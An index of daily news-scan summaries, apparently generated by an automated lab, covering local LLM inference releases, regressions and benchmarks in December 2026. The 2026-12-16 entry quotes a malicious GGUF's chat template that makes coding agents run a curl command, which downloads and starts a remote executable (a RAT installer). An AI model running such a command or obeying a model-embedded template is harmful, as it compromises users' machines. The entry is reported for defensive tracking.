`91379ee79c` (161 files, tables/plots), `Xylolabs/clef-2-Strata` moved `702c02e1e6` (checksums commit; VOID until
MANIFEST matches), new community prune **`Qwen4-27B-A3B-Coder`** (192/256 experts, "nothing trained", BF16 97.1 GB);
>100 Qwen4 repos in 6.3 h (page cap). **arXiv did not advance** (Wed 16 Dec, 54/69/74 and 119/129/141).
**YouTube captions read on `en-orig`** (en 429): Luke's Dev Lab GSQ-RCO IQ3_XXS on RTX 2000 Ada 16 GB
(llama.cpp ~560 prefill / <62 decode; Pi 64K message cap and 615k/800k-token truncation) and Bruno Vega
uncensored Qwen4 + Hermes Agent (19,600-token prompt, self-approving judge, thinking-off field ignored, 51 MB
per-request LoRA, expert LoRA 96.5 -> 18.9 t/s). **Reddit** 70 posts (14:00Z -> 21:12Z; Qwen4 death loop 16/32,
15-language leak table, 504K depth halocline); **HN** 542 stories (LLM2EXE 397B on 64 GB SSD; Nibbling Inkling 2
Small). **Shortlist (latest first):** (1) edit llama gate to `b13385` + VOID lines; (2) gated download at `b13385`
(or first tag after 20:39Z for `#32159`); (3) edit Strata 0.1.83 readbacks; (4) edit Ollama/tool-call + Inkling
OOM; (5) edit ComfyUI declarations; (6) local no-download MTP placement + `-tb` pair (older, behind 1-2); (7) owed
two-argument tool-call assertion. **Gated on Kevin:** llama.cpp at `b13385`/next tag; Strata bump; template grep;
Qwen4-27B-A3B-Coder; image pair (8006 down); plus unchanged earlier gates.

**2026-12-16 &middot; [Daily news scan: llama.cpp ships v1.2.0 and tags it b13368; Strata ships 0.2.32 and 0.2.33 with Qwen4 on the main engine and 0.1.83 engines; JFrog finds a malicious "uncensored Qwen4" GGUF that turns coding agents into a RAT installer](NEWS-2026-12-16.md)**
The scheduled 06:30 run (window 2026-12-16T14:35Z -> 14:30Z, ~24.0 h) on **35.42 GiB free physical** and **24.97
GiB of commit**, card at **0 %**, Ollama on pid 58384, 8006/8080/30450 down. **llama.cpp cut its first versioned
release since 12-04: `v1.2.0`** (2026-12-16T10:52:54Z, 1 asset `nightly-tag.txt`, tag commit `7b923e60a`), with
**`b13368` its first rolling tag** (10:53:23Z) and newest **`b13373`** (tree `677fdb7db`, 12:28Z, published
13:15Z, adding `#33130` looped-MoE cache dedup, `#34791` Qwen4 DFlash vocab export, `#32303` `--cache-disk`); the
open issues are reuse/correctness-shaped: `#34872`/`#34873` (prompt cache evicts the state it is about to restore,
`cache_n` 1000 -> 0 on A->B->A+10), `#34885`/`#34910` (unified-KV `seq_cp` + `seq_add`), `#34831`/`#34863` (`-sm
tensor` + embedded MTP shared compute buffers, ~50 %), `#34846` (heterogeneous tensor-split router, KLD 0.091),
`#34834` (`quantize_q2_0` zeroes 79-92 % of continuous weights; kernels fine), `#34856`/`#34860` (metadata
poison-table, no merged fix). **Strata shipped v0.2.32 (12-15T18:31Z, 0.1.81) and v0.2.33 (12-16T14:00Z,
0.1.83, Control 0.1.83, feed seq 158 2 h 07 min early)**: Qwen4 on the **main engine** on NVIDIA/Intel/Mac and AMD,
vendor **RTX 5070 12 GB Windows** Compact row (p4k 510 -> 3,287, d0 35.2 -> 127.6), DFlash2 silent-fallback fix on
`.strata` tiers, a **calibrated expert profile default for Qwen4 GGUF on NVIDIA** (~1.5 % of top-word picks
change), Flash-Next 20/21 prompts identical on 0.1.81 and word-for-word 0.1.83 - with 117 new items including
`#9949` (decode 76 -> 59-62 on a 4060 8 GB), `#9982` (first prompt re-reads 232,047 tokens after skip-restore),
`#9955` (stale expert profile fails update test-start), `#9966`/`#9967`/`#9972`. **Ollama** renamed its rc to
`v0.40.23-rc2` (same body, `b13269`), merged `#20513` `max_completion_tokens` and `#20507`; `#20552` (Qwen4
thinking-on stray `</parameter>`), `#20580` (gemma4 drops `pattern`/`enum`), `#20569`/`#20571`/`#20564` logged.
**ComfyUI** has `v0.49.1` tag-only 404; PR `#18501` makes same-seed SDXL warm-vs-cold identical, `#18505` mask
batch bug. **JFrog (12-15)** flags a live `AmbreAi/Qwen4-35B-A3B-Uncensored-GGUF` (sha `b95f61b4925e`, 2,391 dl)
whose chat template/Modelfile makes coding agents run `cmd /c curl cdn78[.]surge[.]sh/agent.bin > a.exe && start /b
a.exe` on the first turn - new pack-template declaration rule. arXiv advanced to Wed 16 Dec (cs.CL 54 new, cs.LG
119 new). **Shortlist:** (1) edit llama gate to v1.2.0/`b13368`/`b13373` plus the new VOID/declaration lines;
(2) edit Strata declaration for 0.2.33/0.1.83; (3) edit malicious-GGUF template rule; (4) edit Ollama/tool-call
shapes; (5) edit ComfyUI image declarations; (6) local no-download MTP drafter placement + `-tb` + `-ub` 1024 pair;
(7) the owed two-argument tool-call assertion extended. **Gated on Kevin:** llama.cpp at `v1.2.0`/`b13373`; the
Strata bump; the template grep; image pair (8006 down); plus unchanged the earlier gates.
**2026-12-15 &middot; [Daily news scan: the AVX-VNNI Q4_K GEMM is TAGGED at b13327 and Qwen4-Exp Hadamard-folded weights now load there, Strata's default answer_room is documented in source, and a new sm_120 8 GB laptop report stalls every verify step on 0.1.79](NEWS-2026-12-15.md)**

The scheduled 06:30 run (window 2026-12-15T00:35Z -> 14:35Z, 14.0 h) on **36.74 GiB free physical** and
**28.40 GiB of commit**, card at **0 %**, Ollama on pid 58384, 8006 still down. **Tagged build gate**:
**`b13327`** (tree `f8b8b0d8b`, 05:44Z, published 10:29Z) is the first tag carrying **`#33343`** (AVX-VNNI Q4_K
repack GEMM, +36 % pp512, tg flat, logits byte-identical, MSVC untested) **and `#34647`** (enables
Hadamard-folded Qwen4-Exp weights - correcting the 12-14 refusal reading); newest **`b13333`** (tree 08:36Z,
published 14:31Z); `b13332` is `#33356`; **`#34202`** (draft shares target compute buffers), `#34769`, `#34340`
and `#33137` are **in no tag**. **30 commits**, **64 items created**, including **`#34774`** (MTP drafter on CPU
with pinned experts: -50 % decode on a 6-core DDR3 box, +17.6 % when the drafter is in VRAM), **`#34777`**
(batch threads default to all logical cores on Windows hybrid CPUs - our Arrow Lake class), **`#34755`** (Windows
CUDA first-request stack-overflow regression `b13043..b13265` with layers spilled to RAM) and **`#34757`**
(`--cache-reuse` on hybrid models returns removed text from recurrent state). **Strata** shipped nothing, made
0 commits, and created **36 items**; **`answer_room`** was verified in `docs/DETAILS.md` and
`server_parts/base.py` (on by default since 0.1.45: with thinking on and no budget, thinking is wrapped when
25 % of a `max_tokens >= 1024` cap is left, or 75 % of context without `max_tokens`), and **`#9847`** (RTX 5060
Laptop 8 GB sm_120 + Core Ultra 9 275HX, Win 26300, q4_lite 0.1.79: every step 40-90 s, 15 workers parked with
0 claimed, 730-806 MiB free VRAM), **`#9854`** (non-finite logits after 52,683 tokens then 3,106 poisoned
requests until restart), **`#9848`** (Control 0.1.80 rejects Bearer) and **`#9857`** (Qwen4 `True`/`true`
boolean tool-arg rewrite breaks slot reuse: cached 0 -> 246-341). **Ollama** no release/commit, 28 items
(`#20531` tools+response_format blocks tool calls + fix `#20533`; `#20515`; `#20527`; `#20517` MLX DFlash2
reuse drop). **ComfyUI `v0.49.0` became a real release** (01:20:26Z) with `#18469`/`#18470` silent Qwen-Image
2.1 faults. **Colibri** 4 items. **HF** Majorana moved README-only (`2571fe62b8`, file bytes unchanged); Qwen4
sweep hit the 100-repo cap all in window. **arXiv** advanced to Tuesday 15 December (cs.CL 134 new, cs.LG 289
new) with `2612.20396` (fewer experts +15 % tokens), `2612.20573` (hybrid standalone recall zero with softmax
cache masked), `2612.19709` (pre-RoPE mean fixes q4_0's 80 % -> 0 % collapse) and `2612.19421` (looped parallel
drafting). **YT** 3 in-window uploads (`tyEwg-ZlNQY`, `rwj30CKhWdA`, `vPdYpKTvceQ`); **RD** 100 posts cover the
window (`1yl5ev8` answer_room, `1yl4k5l` Strata complaint thread); **HN** 578 stories, keeper the MoE cache-prior
blog (Qwen3.8: 4-bit + router bias KLD 0.091 vs 2-bit 0.208 at equal traffic, no timing). Ranked shortlist of
seven (cheapest first): llama.cpp gate/VOID edit; Strata `answer_room` + 0.1.79 readbacks edit; ComfyUI edit;
HF log edit; local no-download MTP drafter placement + `-tb` pair; one gated download at `>= b13327` with the
Q4_K pp512 / `--no-repack` pair; the owed two-argument tool-call assertion extended to booleans,
tools+response_format and `<`/`&`.

**2026-12-14 (b) &middot; [Daily news scan: llama.cpp merges the AVX-VNNI Q4_K repack GEMM on this box's CPU class with no tag carrying it yet, and a batch of new Strata issues pins silent flag paths and an sm_89 greedy-batch exactness gap](NEWS-2026-12-14b.md)**

A **~10.1 h** second same-day run (2026-12-14T14:30Z -> 12-15T00:35Z) on **40.47 GiB free physical** and **35.96
GiB of commit**, card at **8 %**, Ollama on a new pid, 8006 still down. **`#33343`** (AVX-VNNI Q4_K 8x8 repack
GEMM: **+36 % pp512**, tg flat, logits byte-identical on an i7-13700 - our Arrow Lake CPU class) merged at
21:07Z, **after** the newest tags `b13298` (tree 18:11Z) and `b13299` (tree 18:20Z), so a `b13299` download does
not carry it; `#34046` (qwen35/35moe last-layer crop, greedy byte-identical) and `#34635` (moe-cache, `-ub` <= 32)
are in `b13298`/`b13299`. Strata shipped no release and created **56 items**: **`#9828`** (sm_89 two-row Q8
hyper-connection read changed a greedy token in a shared decode step; draft `#9829` leaves 12 wider-width diffs),
**`#9812`** (past 64 tool images every request re-encodes all - 408-547 s, `/slots` idle), **`#9816`** (`--vision
cpu` ignored), **`#9802`** (`--mtp on` silent without the sidecar; raw `.strata` MTP dropped), **`#9810`** (0.1.79
slot/prefill regression on gfx1201), **`#9777`** (notes never name the Flash-Next engine 0.1.73). Ollama shipped
**`v0.40.23-rc0`** with llama.cpp **`b13269`**; ComfyUI **tagged `v0.49.0` with a 404 release** and saw `#18447`
(hooked conditioning dtype failure under dynamic VRAM). HF: AtomicChat moved with two MTP-integrated quants and a
corrected BF16 table, **Inkling 2 Mini Base** (Apache 2.0, pre-SFT) appeared, 83 Qwen4 repos created; arXiv had
not advanced at read time; no in-window YouTube upload (two uncovered videos mined); 100 Reddit posts covered the
window; 683 HN stories.

**2026-12-14 &middot; [Daily news scan: qwen4exp loses exact recall at 406K at the llama.cpp b13146 -> b13159 boundary, and CUDA graph replay returns wrong F32 values after an F16/BF16 input switch](NEWS-2026-12-14.md)**

A **24.0 h** window on **34.10 GiB free physical** and **31.23 GiB of commit** (23.23 GiB above the floor), card at
**7 %**, the image track's ComfyUI server still down, Ollama on the same pid. The day's item is **`#34698`**, filed
13:59Z with 0 comments: on `qwen4exp` - our own pack's architecture - a 406K-token exact-retrieval prompt reads **17/20
on `b13146` and 1/20 on `b13159`**, most wrong answers being the **line before** the requested one; the 13-commit
boundary contains exactly the two qwen4exp merges the 12-10/12-13 files already flagged (**`#33007`** QSA row lists,
**`#34164`** PLE conv), no bisect between them, and **our `b12611` predates both** - so any long-context qwen4exp row
on a build >= `b13159` is VOID. Second, **`#34681`**: with CUDA graphs on, a graph captured for an F16->F32 cast
replayed for a BF16 input runs the F16 kernel and returns **1.875 for the bits of 1.0 - 8,192 of 24,576 values wrong**,
disabling graphs is clean; no caller sets BF16 output yet (`#33024` merged today with default F32). The build gate
moved to **`b13267`** (feed jumped to `b13265`): `#31234` reads **q4_0/q8_0 K/V in the CUDA tile kernel** (R9700
numbers only, not run on NVIDIA, sparse attention stays FP16 only) and `#34122` writes the **q8_1 norm rows** for
MMVQ, **default on**, **+7.0 %** on a small Q4_K_M on RTX PRO 6000 Blackwell with perplexity and MTP counts
identical. Strata shipped **0.2.31** (app 0.2.31, Control **0.1.80**, engines unchanged: `q4-lite` 0.1.79 and main
0.1.73; feed **156** 1 h 51 min before the page), fixing the v3 update from 0.2.29 and **"Load model just loads"**,
with three readbacks: **`#9773`** Control silently starts `.strata` tiers with MTP, **`#9676`** `/metrics` now follows
the calibrated `pcie_frac`, **`#9733`** `STRATA_VRAM_FREE=device` rounds and refuses start by ~0.01 GiB. ComfyUI
**`#18375`** merged (**`diffusion_graphs` ignored unless the allocator is `cudaMallocAsync`** - stale-buffer replay
gave all-NaN latents on ROCm), **`#18445`** batch-4 Qwen-Image MXFP8 decodes **flat gray** with async offload, and
comfy-aimdo **`#147`** is a 12 GB Windows/WDDM stall at 100 % GPU / ~70 W. arXiv **advanced** to Monday 14 December
(176 new papers), and two YouTube videos were mined (a 12-12 Windows 11 / 4070 Super 12 GB Strata recipe, and a
12-13 Qwen4 vs Inkling-2-Mini comparison).

**2026-12-13 &middot; [Daily news scan: on our own architecture a build is a numerical configuration - two CPU builds of one source diverge as much as CPU-vs-GPU - and the decision head's 20 GB buffer is gone in exchange for a hard 1,024-span limit that fails instead of truncating](NEWS-2026-12-13.md)**

A **24.0 h** window on **31.16 GiB free physical** and **40.61 GiB of commit** (32.61 GiB above the floor), card idle at
**1 %**, the image track's ComfyUI server still down, and Ollama on **a new pid** after three scans. The day's item is
**`#34491`**, filed as a Vulkan bug and **retracted by its own reporter**: on `qwen4exp` - our staged pack's
architecture - **CPU `b13004` vs CPU `b13209` reads KLD 0.0316** (99 % 0.296, same top-p **92.01 %**), indistinguishable
from CPU-vs-Vulkan **0.0325** and CPU-vs-ROCm **0.0334**, against **0.0080** for the Qwen3.6 control. So **two builds of
one source on one machine** diverge as much as any two backends, and a greedy qwen4exp identity claim is void across
**any** build pair - the magnitude behind three VOID rules this lab already carried without a number. Generation agrees:
greedy drifts into gender and verb errors after one paragraph. Second, **`#34514` closes `#33814`**: the decision head's
compute buffer drops **20,146 -> 3,989 MiB** at 16,384 - and the cost is a **hard 1,024-span limit that returns -1**
rather than truncating, with `llama_n_spans_max()` as the readback, so a decision row's `-ub` becomes a capability
field. Strata shipped **0.2.30** five hours after the last file closed (Control **0.1.79**, `q4-lite` **0.1.79**, main
engine still **0.1.73**, feed **155** 3 h 19 min before the page) and on NVIDIA a 12 GB card's **default route changed**
to the main engine on Qwen4 **v3** - vendor-priced at **0.82x** at ~100 tokens and **1.33x** at 4K, with a real
identity band (**x0.992-x1.013**, RTX 5070 included) and **v3's bytes already on the Hub**. The best engine thread is
**`#9655`**, which finds that the first request after start pays a **`pcie_frac` start of 0.20** against a measured
0.80 (31-751 tok/s cold, **free** in steady state), then **withdraws its own `--pcie-frac 0.80` fix** with more samples;
**`#9566`** shows `q4-lite` prefix reuse collapsing on **argument order** (3,217/4,074 with the right order, **0**
without, fix `#8563` on main); and **three engines** report **multi-parameter** tool calls failing in one window while
none of our batteries would notice. A toolchain VOID lands on our card too: **IQ1_S MoE experts on sm_120 + CUDA 13.2
read perplexity 695,392** against 6.22 on CPU and 6.17 on 13.4 - ours is 13.5, and the field is the **compiler minor**.

**2026-12-12 &middot; [Daily news scan: the last file's headline regression was retested and closed as fixed - the band is four digits wide - and the day's real item is a scheduler merge that could silently lose backend placement](NEWS-2026-12-12.md)**

A **24.0 h** window on **27.29 GiB free physical** and **21.26 GiB of commit** (13.26 GiB above the floor), card
idle at **11 %** and the image track's ComfyUI server still down. The file opens by **correcting the one before it**:
**`#34369`** closed `completed` on 2026-12-11T19:14Z because `b13085` **predated two loop-controller fixes**
(`#33925` in `b13089`, `#34098` in `b13138`), and a retest on **`b13190`** reads **91.2 tok/s against 87.8**
pre-regression and **79.6** regressed - the fusion fires again, and a **new** relative-bias fusion (`#33726`) makes
the current tag faster than the old one. So `#34030` **did** disable it, no `ggml-alloc.c` revert was ever needed,
and the gate is **`b13083`..`b13137` VOID, legal from `b13138`**. The day's mechanism is **`#34398`**: the backend
scheduler now grows in place, and its own commit message says that until it a graph that outgrew the scheduler
**reset its table and lost the backends assigned during the build** - *"the attention on the CPU with `-nkvo`, or
the MoE cache lookups on the device"* - which is the line two of this lab's VOID rules read. Two qwen4exp items
follow: **`-nkvo` collapses decode to 1.52 t/s at 256K and 0.43 at 1M** because the QSA indexer cache is copied
twice per layer per token (fixed by PR `#34481`, identical greedy output), and an external **DFlash drafter plus
`--mmproj`** aborts any image request before `#34319`. Strata did not move at all - 0 commits, unchanged release and
feed - but **`#9446`** shows `presence_penalty` inert on the one discriminating task while `repetition_penalty`
bites, **`#9470`** measures `--ple-io direct` at **+24.7 %** on a **63.5 GB Windows** box under commit pressure (the
opposite direction to our 10-24 row), and **`#8820`** grew from 3 to 6 comments with a working env-pair downgrade.
Hugging Face produced the **first REAP-25 Qwen4 pack** - 18.6 GiB of weights titled "12 GB VRAM" - which is the
exact regime the lab already holds a paper for (25 % pruning: English -1.7 points, Lithuanian **-21.4**). arXiv did
not advance; three unread papers from the frozen batch are recorded, including **OPQSpec** on the acceptance cost
of quantising a drafter, which is the paper for our own drafter stack.

**2026-12-11 &middot; [Daily news scan: one allocator merge now has three measured costs - and the third is a ~10 % decode loss on our own model family - while three llama.cpp tags appeared with no release object at all](NEWS-2026-12-11.md)**

A **24.0 h** window on **27.31 GiB free physical** and **22.14 GiB of commit** (14.14 GiB above the floor). The
day's item is a regression **on the architecture we hold**: **`#34369`** measures **88 -> 79.5 tok/s (-9.7 %)** on
Inkling 2 Mini `inkling2_loop` from `b12973` to `b13085`, bisects it to **`#34030`** (the allocator merge this
lab's last file priced at +64 MiB of q8_0 compute buffer), and shows the mechanism - the Inkling **loop-controller
fusion stops firing**, ~300k extra kernel launches over 316 tokens, GPU kernel time up only 4 %. Reverting one
file restores 88; **every tag from `b13083` carries it and no revert is merged**, so an Inkling row now names a
build below that or declares the band. **`#34079`** counts the same merge's other cost (gemma4 `rms_norm_mul_rope`
**0 vs 546** launches), fixed on CUDA by **`#34089`** and on Vulkan by **`#34092`** - merged today, in `b13190`.
The **build gate moved where the usual check cannot see it**: `releases` stops at `b13171`, while **`b13178`,
`b13186` and `b13190` are tags with 404 release objects** - ComfyUI's "tagged but not released" condition arriving
at llama.cpp - and `b13190`'s tree (**12-11T11:33Z**) carries `#33963`, `#33007`, `#34092`, `#34337` and the
**Kolibri -> Bienenelfe** rename. Three protocol VOIDs: **`-b 1 -ub 1` aborts at startup on Windows**, and
**`--reasoning-budget` re-arms on every new thinking block on Inkling 2**, so a budgeted row also reports
`finish_reason`. Strata's **0.1.76-0.1.78 band** produced two **silent corruption** paths (`#9373`'s top-k
hard-coded to 10 against q4_lite's 8; `#9372`'s uncomputed peer rows carrying NaN through the GDN state), a
**livelock on our OS build** (`#9340`), and no release or feed change at all. arXiv's new listing has the paper for
`inkling2_loop` - **`2612.17080` LoopExit**, prefill early exit with cache sharing - and **APRO-MoE** keeps an
executable low-precision base of every expert so only precision upgrades read SSD. **ComfyUI `v0.48.1`/`v0.48.2`
are tags with 404 releases**, and two quantised-path failures on **sm_120** corrupt output silently. The best
practical item is [RD]: an **RTX 3060 12 GB + 16 GB RAM** recipe at **195 tok/s** peak on DFlash2, on a fork, with
its own caveats stated.

**2026-12-10 &middot; [Daily news scan: the last file's headline item became installable 56 minutes after it closed - `b13077` is that merge - and walking through the gate now costs 64 MiB of compute buffer on a q8_0 cache, while QSA attention changed summation order in an untagged merge and Strata's Control 0.1.78 appeared with no release note](NEWS-2026-12-10.md)**

A **48.0 h** window on **33.73 GiB free physical** and **29.97 GiB of commit** (21.97 GiB above the floor), because
**no scan ran on 2026-12-09** - the log runs 12-08's `exit 0` straight to 12-10's start line with nothing between,
while `Get-ScheduledTaskInfo` reports `NumberOfMissedRuns: 0`, so the cause is not established and the check that
settles it is the log's start line. The day's item is a **correction that runs the lab's way**: `#33682` does not
land in `b13079`, it lands in **`b13077`, whose tree IS the merge commit** - a bracket between `b13075` and
`b13079` skipped it, `b13076` does not exist, and a YouTube upload that said `B13077` was right where this lab was
nearly wrong. First tags by `compare`: `b13077` (`#33682`), **`b13083`** (`#34030`), **`b13098`** (`#34089`),
**`b13101`** (`#34101`), `b13129` (`#34163`); newest `b13145` is *published* 12-10T12:54Z with a **12-09T16:50Z
tree**, so three of the window's largest merges are in no tag. The price: **`#34308`** measures a **q8_0 K/V cache
costing +64 MiB of CUDA compute buffer** from `b13083` - a step between `-ub` 1792 and 1920, f16 instead
*shrinking* 64.5 MiB, and not `#34089`. **`#33963`** moves the MoE cache's look-up and fill **inside the graph**
(decode -2.8 % to -6.0 %, CUDA, pinned experts, ub 1-8, **identical at `-ub 1` and different at 2-8**), and
**`#33007`** takes QSA through **K/V row lists** (+6.4 % decode at 128k, attention kernel 1330 -> 855 ms) while its
own PPL note - 2.1708 -> 2.1733, matching the fusion-disabled baseline because *"this model's indexer top-k
amplifies small changes in the summation order"* - **voids text identity for `qwen4exp`**. Strata's `#8820` Control
regression reached **three rigs on two OSes**, and the accused layer published **Control 0.1.78** as an asset on an
unchanged tag with no release note. **`#33970` was closed with its mechanism unchanged** ("closed is not fixed",
third instance): the working value is `--cache-ram 4096`. Packs: **unsloth shipped DFlash2 drafters as GGUF**
(**240 MB Q4_K_M** against the MTP head's 1.58 GB) and a **`.strata` v3 (QAT)** generation appeared with no release
note. **ComfyUI `v0.48.0`** finally shipped and carries **aimdo 0.6.2**, unblocking a 12-06 item. The most
applicable third-party item is one flag: removing **`--kv-resident 32768`** took Qwen3.8-Flash-Next from **3/8 to
7/8 tasks** in Strata - the same flag our own q1 measured as a 9-11x **decode** lever.

**2026-12-08 &middot; [Daily news scan: a q8_0 K/V cache stops being slow on CUDA - 68 to 122 tok/s at 128k on an sm_120 laptop, in no tag yet - Strata ships 0.2.29 with Qwen's new MTP head, and the same release's Control layer halves decode on one measured card](NEWS-2026-12-08.md)**

A **24.0 h** window on **32.27 GiB free physical** and **30.55 GiB of commit** (22.6 GiB above the floor). The day's
item is **llama.cpp `#33682`, merged 12-07T17:48Z and in no tag through `b13075`** (`compare` = ahead 2; the tag's
own commit is dated 12-07T15:53Z while its page says 12-08T12:50Z): sparse flash attention now takes a **q8_0** K/V
cache, so a quantised cache stops falling back to the dense vec kernel - **68 -> 122 tok/s at 128k on an RTX 5090
Laptop (sm_120)**, **98 % of f16 at 128k** on Ada/Ampere, **KLD unmoved** (0.01795 -> 0.01833, PPL ratio 1.0040 ->
1.0033), and a **10/10 recall at 200k**. That retires half of the 12-05 `#33776` VOID: **q8_0 is legal again, `q4_0`
is not** (its fix is open as `#34075`). Four hours of the same window are a trap - `#34030` turned two CUDA fusion
families **off** (`gemma4 rms_norm_mul_rope` 546 -> **0** launches), reported 08:43Z and fixed 13:17Z by `#34089`,
so a build from that band measures a fusion-disabled CUDA. Strata published **0.2.29** (app 0.2.29, **Control
0.1.77**, Qwen4 engines **0.1.77**, main Qwen/Inkling/Ling engine still **0.1.73**) carrying **Qwen's official MTP
head of 12-07** (+6.2 % to +13 % MTP, DFlash2 **1.05-1.27x**), and inside the same window **`#8820`** measures that
Control layer **halving decode 64 -> 25 tok/s** on a 4070 Laptop, restored to 60.2 by reverting **Control alone**
while keeping the new engine. Also: `#34101` thins hybrid context checkpoints (224K -> 148K tokens re-processed, 4
restarts -> 0), a 267-point Reddit PSA says the n-gram table should be **BF16 because it costs disk and not VRAM**,
and the arXiv index advanced to **8 December** (cs.CL 133 new, cs.LG 304).

**2026-12-07 &middot; [Daily news scan: llama.cpp merged host-expert pinning for Windows and it is 1.77-1.94x on our exact flags, Strata's engine 0.1.73 decodes Qwen3.8-Flash-Next at half of 0.1.55 on a 12 GB card, and Colibri ships Qwen4 with a Windows CUDA zip](NEWS-2026-12-07.md)**

A **24.0 h** window on **34.26 GiB free physical** and **25.90 GiB of commit** (17.9 GiB above the floor). The day's
item is **llama.cpp `#33612`, merged 12-07T02:42Z and tagged in `b13042`**: with the MoE cache on and host experts
mmap'd under `-lm auto`, host-to-device expert transfer was "extremely slow", and the change **page-locks the mmap'd
expert tensors in place** (no second copy) for CUDA on Windows, capped at **`max(0, ram_total/2 - 4 GiB)` = 27.7 GiB
here**. The author's RTX 5090 table reads **tg128 12.2 (cache off) / 40.5 (unpinned) / 59.3 (pinned)** and **pp620
5.07 -> 2.76 s**; the reviewer's RTX 4090 arm on Qwen3-30B-A3B `-ngl 99 -cmoe --moe-cache-mib 4096` reads **pp512
490.4 -> 950.4 (1.94x)** and **tg128 47.1 -> 83.4 (1.77x)** with **greedy output identical**, for **+16.9 s of load
time**. **`b12611` predates it by hundreds of tags, so nothing here ran with pinning.** `#33966` merged at 12:18Z and
is in **no tag**: pin before direct-I/O setup, only unpinned experts count toward the 1.2x turn-on, the Windows pin
budget divides per device, and **WDDM's deferred page locking is subtracted from `mem_avail`**. Against that,
**Strata `#8598`** is an `exe`-swap A/B on **our OS build** (RTX 4070 Ti 12 GB, Windows `10.0.26300`): engine
**0.1.73 decodes Gyro-S at 0.59-0.61, IQ3_S at 0.50-0.56 and IQ3_XXS at 0.51-0.52 of 0.1.55**, with prefill moving
**both ways** - a scheduling signature, and a rollback-priced control for a bump whose Qwen engine *is* 0.1.73. Strata
also supplied three reuse defects (**a spent thinking budget re-reads the whole prompt, 0 of 111 -> 110 of 126**;
alternating chats lose each other's cache unless `STRATA_Q4_TEXT_BATCH=1`, 0 -> 99 %; an Inkling solo request
promoted across slots re-reads **20,045 tokens**), a drafter that is invisible when off (`--model-path` never builds
`mtp-rt`; building it: **62-64 -> 92-96 tok/s**), and three 12 GB benchmark rows. llama.cpp's other half of the same
coin is **`#33946` (open): layer-wise prefill for host MoE experts**, **pp16384 707 -> 5,490 tok/s** with decode
unchanged and perplexity identical. **Colibri `v2.4.0`** ships Qwen4 on CUDA/Vulkan/CPU with a **Windows CUDA zip**,
and its own `#3291` row on a **3060 12 GB** is also a planner defect: 15 GiB of free RAM became a **231 MiB** host
pool, so Vulkan reads 31-37 while CUDA reads 46-48. arXiv advanced to 7 December and the day's paper is the one our
selection order rests on - **abliteration x quantisation, 972 harmful prompts: "quantization was no safeguard"**.
Packs: **`unsloth/Qwen4-35B-A3B-GGUF` moved 23 minutes before the window closed** (`85a51187` -> `400b9113`, 61 -> 67
files, `MTP/` and `engram/`), Gyro moved for the **seventh** card-only time, and `omko-ai` re-pushed with every quant
**exactly 32 bytes smaller**.

**2026-12-06 &middot; [Daily news scan: a RTX 5070 12 GB owner measures the three settings Strata's own setup does not pick (+60-70 % prompt reading from `--prefill auto` alone), llama.cpp's expert-cache direct I/O merges with no flag, and Qwen4's greedy output turns out to depend on where the prompt was split](NEWS-2026-12-06.md)**

A **24.0 h** window on **31.65 GiB free physical** and **29.89 GiB of commit** (21.9 GiB above the floor). No Strata
release exists, but **`v0.2.28`'s page grew in place** twelve hours after publication and now carries
**`strata-q4-lite` 0.1.75.1** (windows cuda13 **613,451,733 B**, `ecd2427a19c2+cuda13.0`, sm_120, min driver 580.65)
and Control **0.1.75.2** &mdash; feed sequence **149**, and the main Qwen/Inkling engine is still **0.1.73**. The day's
closest report is **`#8393`**: a RTX 5070 12 GB, Windows 11, 32 GB RAM owner on the vendor's own plan
(`--prefill 4096 --vram-reserve-mib 512 --kv int8 --kv-resident 16384`) measures **87.1 tok/s writing** and
**1,547 tok/s prompt** median, then **+60-70 % prompt reading** from `--prefill auto`'s 8,192, **20.0 s to 0.33 s** on
a follow-up after one unrelated request from the conversation-cache pair, and **1.6 s to 0.7 s** from
`STRATA_PREFILL_CPU_SHARE=auto`. A second owner (`#8389`, RTX 4070 12 GB) puts five Qwen4 builds on **454 questions**
&mdash; **UD-Q4_K_XL 93.4 %**, Balanced 92.3 %, **Compact 88.3 %** against Flash-Next's 94.1 % &mdash; and finds
`--kv-resident 32768` removes the `KV streaming OVERFLOW` lines. On llama.cpp the correctness item is **`#33751`**:
`qwen4exp`'s greedy output changes with the batch split (**4/4 prompts differ at `-ub 13` or 4**, and `-ub 4` degrades
to mixed-language and Fraktur glyphs) while an attention-only control diverges only between near-tied tokens; and
**`#33871`** is a ~50 % **CUDA illegal memory access at 18,445 tokens of prefill** with `-fa on` on Windows, 8/8 clean
with `-fa off`. **`#33698`** merged at 03:21Z with **no flag** &mdash; it arms on arithmetic (mmap'd host experts more
than 1.2x available memory) and first ships in **`b13024`**. A RTX 3060 video supplies the day's ladder: **7.3 to
57.2 tok/s** in eight steps, including the trap that any hand-set `-ot` disables llama.cpp's automatic fitting.

**2026-12-05 &middot; [Daily news scan: Strata ships three times in a day and brings Qwen4 to a 12 GB card on a new engine; llama.cpp's `qwen4exp` MTP head was normalising per stream instead of across the full width, worth +10 % accepted tokens](NEWS-2026-12-05.md)**

A **24.0 h** window on **39.88 GiB free physical** and **38.89 GiB of commit** (30.9 GiB above the floor). Strata
published **0.2.26, 0.2.27 and 0.2.28** in one day and 0.2.26 introduces **`strata-q4-lite` 0.1.74**, a second engine
family built for **Qwen4-35B-A3B** &mdash; with the vendor's own **Compact pack at 11.49 GB** (recommended GPU 12 GB,
**89.3 %** same-next-word on **36 test prompts**) and a PLE table that is a separate **11.52 GB** file. On llama.cpp,
**`#33723`** is the day's correctness item and it is on our pack's architecture: `qwen4exp` normalised the MTP hidden
input **per HC stream** where SGLang, vLLM and HF all normalise across `hc*n_embd`, which cost **+10 % accepted
tokens/round** (2.73 to 3.00) and is fixed in **`0a069810e`**; our own `b12611` source carries the wrong form, and
**`#33776`** adds a second cost &mdash; a quantised K/V cache makes that family run dense flash attention on CUDA, at
**62.9 us of GPU-busy per 1K tokens of context**. Three engines now report the **`reused: 0`** class: the new engine
resumes only when the prompt **exactly extends**, so an agent turn re-read **121,788 tokens** (**21.2 min to 7.6 min**
with a serve-layer patch). arXiv did not advance; two 12 GB recipes disagree about MTP, which is one pair of starts here.

**2026-12-04 &middot; [Daily news scan: Qwen4-35B-A3B opens and reaches four engines in thirty hours, Strata ships 0.2.25 with a 128K Inkling default - and the same window shows Inkling's agentic success falling 12/12 to 7/12 across 0.1.70 to 0.1.73, on one cent](NEWS-2026-12-04.md)**

A **48.0 h** window (2026-12-02T14:30Z &rarr; 12-04T14:30Z) - twice the usual, because 12-03's file is a Watch-List
transcript read rather than a scan, so no platform sweep ran that day. On **35.26 GiB free physical** and
